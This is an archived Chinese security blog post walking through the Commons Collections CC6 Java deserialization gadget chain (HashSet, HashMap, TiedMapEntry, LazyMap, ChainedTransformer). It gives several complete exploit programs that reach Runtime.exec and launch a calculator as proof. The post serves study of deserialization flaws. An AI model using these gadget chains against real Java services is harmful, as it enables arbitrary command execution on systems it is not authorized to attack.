---
title: java_cc链6
author: John Doe
blog_name: ycxlo's Blog
blog_url: https://ilikeoyt.github.io/
source_url: https://ilikeoyt.github.io/2023/10/05/java-cc%E9%93%BE6
published_at: '2023-10-05'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: 这是一条除BadAttributeValueExpException以外调用LazyMa.get方法的链子，也就是cc链5的变形
license: 版权归原作者所有
content_hash: sha256:4d2d26f7cd9078c50f161fb7820f02336907f814fce59386d2dd5bc0b88d2eba
---

> **原文标题**：java_cc链6
> **作者 / 博客**：John Doe（[ycxlo's Blog](https://ilikeoyt.github.io/)）
> **原文链接**：<https://ilikeoyt.github.io/2023/10/05/java-cc%E9%93%BE6>
> **发布日期**：2023-10-05 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这是一条除BadAttributeValueExpException以外调用LazyMa.get方法的链子，也就是cc链5的变形

## 环境

- apache commons collection3.1-3.2.1
- jdk1.7，1.8

调用链

```
HashSet.readObject()->
     HashMap.put()->
           HashMap.hash()->
                  TiedMapEntry.hashCode()->
                    	TiedMapEntry.getValue()->
                        	LazyMap.get()->
                            	ChainedTransformer.transform()->
									InvokerTransformer.transform()->...
```

## 分析调用链

![img](https://ilikeoyt.github.io/image/cc61.png)

判断调用该代码的对象是否为LinkedHashSet类的实例，由于我们本身就是使用HashSet类调用该代码，所以this为HashMap，判断为假，实例化HashMap类，然后调用HashMap的put方法

![image-20230528092213063](file:///D:/%E7%AC%94%E8%AE%B0/%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0/java%E5%AE%89%E5%85%A8%E5%85%A5%E9%97%A8%EF%BC%88%E4%BA%8C%EF%BC%89%EF%BC%88cc%E9%93%BE6%EF%BC%89.assets/image-20230528092213063.png)

接着调用hash方法

其实这两步是可以省略的，我们可以看一下HashMap的readObject方法

![img](https://ilikeoyt.github.io/image/cc62.png)

这里直接就调用了hash方法，继续

![img](https://ilikeoyt.github.io/image/cc63.png)

调用key的hashcode方法，这里的key在我们调用put方法时是可以赋任意值的，将它赋值为TiedMapEntry

![img](https://ilikeoyt.github.io/image/cc64.png)

继续调用getValue方法

![img](https://ilikeoyt.github.io/image/cc65.png)

后面就和5链一样的了，就不分析了

如果是jdk1.7的版本，只需把HashMap.put()改为HashMa.putForCreate()即可

## 尝试编写exp

```
package main.java.cc6;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class test {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        System.setProperty("org.apache.commons.collections.enableUnsafeSerialization", "true");
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map useless = new HashMap<>();
        useless.put("value","ycxlo");
        Map lazymap = LazyMap.decorate(useless,chainedTransformer);

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"123");

        HashMap hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,"ycxlo");
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(hashMap);
        oos.flush();
        oos.close();

        ByteArrayInputStream bais = new ByteArrayInputStream(baos.toByteArray());
        ObjectInputStream ois = new ObjectInputStream(bais);
        ois.readObject();
        ois.close();
    }
}
```

弹出了计算器，但是有个异常产生

![img](https://ilikeoyt.github.io/image/cc66.png)

看了其他师傅的文章，大概是因为我们在执行这段代码时：`hashMap.put(tiedMapEntry,"ycxlo");`，就已经执行了计算器的命令，而并没有达成反序列化执行命令，因为HashMap的put方法代码与利用的readObject方法代码基本类似。

解决办法是：先将一个空值的Transformer赋值给chainedTransform，这样在put方法时就不会执行命令，而后利用反射修改chainedTransform的ITransformers属性为实际的Transformers数组

修改exp

```
package main.java.cc6;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class test {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        System.setProperty("org.apache.commons.collections.enableUnsafeSerialization", "true");
        Transformer[] faketransformers = new Transformer[]{};
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(faketransformers);
        Map useless = new HashMap<>();
        useless.put("value","ycxlo");
        Map lazymap = LazyMap.decorate(useless,chainedTransformer);

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"123");

        HashMap hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,"ycxlo");
        Field field = ChainedTransformer.class.getDeclaredField("iTransformers");
        field.setAccessible(true);
        field.set(chainedTransformer,transformers);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(hashMap);
        oos.flush();
        oos.close();

        ByteArrayInputStream bais = new ByteArrayInputStream(baos.toByteArray());
        ObjectInputStream ois = new ObjectInputStream(bais);
        ois.readObject();
        ois.close();
    }
}
```

虽说这样改完没有异常了，但是计算器没了….

调试一下，发现`hash(key)`中的key变成了123，而不是TiedMapEntry对象

这是因为在执行put方法时，会在LazyMap执行get方法，而执行后会出现这种情况：

![img](https://ilikeoyt.github.io/image/cc67.png)

此时key和value均为我们实例化TiedMapEntry时的key值（poc中为123），导致hashMap中被赋值一个键值对123⇒123，当我们反序列化再次调用该方法时，key的值为123，在if条件进行判断时，结果为真，跳出语句。

那解决办法也就知道了，将123这个key删除即可

```
package main.java.cc6;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class test {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        System.setProperty("org.apache.commons.collections.enableUnsafeSerialization", "true");
        Transformer[] faketransformers = new Transformer[]{};
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(faketransformers);
        Map useless = new HashMap<>();
        useless.put("value","ycxlo");
        Map lazymap = LazyMap.decorate(useless,chainedTransformer);

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"123");

        HashMap hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,"ycxlo");
        lazymap.remove("123");

        Field field = ChainedTransformer.class.getDeclaredField("iTransformers");
        field.setAccessible(true);
        field.set(chainedTransformer,transformers);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(hashMap);
        oos.flush();
        oos.close();

        ByteArrayInputStream bais = new ByteArrayInputStream(baos.toByteArray());
        ObjectInputStream ois = new ObjectInputStream(bais);
        ois.readObject();
        ois.close();
    }
}
```

## HashSet链

```
package main.java.cc6;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class cc6 {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        System.setProperty("org.apache.commons.collections.enableUnsafeSerialization", "true");
        Transformer[] faketransformers = new Transformer[]{};
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(faketransformers);
        Map useless = new HashMap<>();
        useless.put("value","ycxlo");
        Map lazymap = LazyMap.decorate(useless,chainedTransformer);

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"123");

        HashSet hashSet = new HashSet<>(1);
        hashSet.add(tiedMapEntry);
        lazymap.remove("123");

        Field field = ChainedTransformer.class.getDeclaredField("iTransformers");
        field.setAccessible(true);
        field.set(chainedTransformer,transformers);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(hashSet);
        oos.flush();
        oos.close();

        ByteArrayInputStream bais = new ByteArrayInputStream(baos.toByteArray());
        ObjectInputStream ois = new ObjectInputStream(bais);
        ois.readObject();
        ois.close();
    }
}
```

[java_cc链5](https://ilikeoyt.github.io/2023/07/19/java-cc%E9%93%BE5/)

[java_cc链7](https://ilikeoyt.github.io/2023/07/19/java-cc%E9%93%BE7/)

© 2024 ycxlo

Powered by [Hexo](https://hexo.io/) & [NexT.Muse](https://muse.theme-next.org/)
